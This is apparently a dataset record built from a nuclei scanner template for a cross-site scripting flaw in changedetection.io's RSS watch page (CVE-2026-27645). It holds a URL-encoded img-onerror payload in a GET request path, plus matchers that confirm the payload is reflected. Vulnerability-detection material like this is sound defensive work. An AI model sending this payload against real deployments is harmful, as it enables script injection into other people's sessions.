# Slot: f4c82a9ee0bf47db
## Domain
security/nuclei/medium

## Invariant
Changedetection.io RSS Single Watch - Cross-Site Scripting

## Context
tags: cve, cve2026, xss, changedetection, rss
cwe: CWE-79
provenance: nuclei-templates/http/cves/2026/CVE-2026-27645.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}']
- mimic:http_request method=GET paths=['{{BaseURL}}/rss/watch/%3Cimg%20src%3Dx%20onerror%3Dalert(document.domain)%3E?token={{rss_token}}']

## Gate
- dsl part=body values=['contains_all(body, "rss?token=", "Change Detection")'] cond=or
- dsl part=body values=['status_code == 404', 'contains(content_type, "text/html")', 'contains_all(body, "<img src=x onerror=alert(document.domain)>", "Watch with UUID")'] cond=and

## Embedding
5vIT9BbxAAD1BQr9CAsG6PwFAxcWDwfq9w4I8OjUCd8CAggH9vMJBhUK7gfd+QAJAgoC8gkDCvUTHf/+/RLFIgkbAPb2+PcA5Qz/Dvz67//x/+v9CwkSESj8+/UzAub4GBjweu8N8fEf7QDlEQb7ABrX+gPxGgYB+g0W9QoTEybzCv0F9woNHPv1Cu/z/QjsCBn4B/f09xns9eoHBPX5+gX3/h0IywoXAwT9+AbkC/4eCxP+BPP8HvsCAQESEgHr9vcIGvwD//4SB+z26QH59QwH/BEB9ujx8RUZ++cF/oHoAf/77wP/BA0eIu3TEwkU7vz7+/wB5RQNKAgH8vkHGdkFDw0Z+fsB8QTjA/r+8xUF+gr+FBH5AfQD+PUJ8+wTAwbxD/LoF/z7/Afe/vYQDQMGEf4R7/0RAffp5wEc7Z/9Egv3/gbr4Q/3DAUC+hkS+AL8Df9DIQEE9g8G+ej//vb8/vL8C/TkB/AAJQH4+g7++vrwBQQS/wIH+v35BwPu

## Metadata
- source: marked
- severity: medium
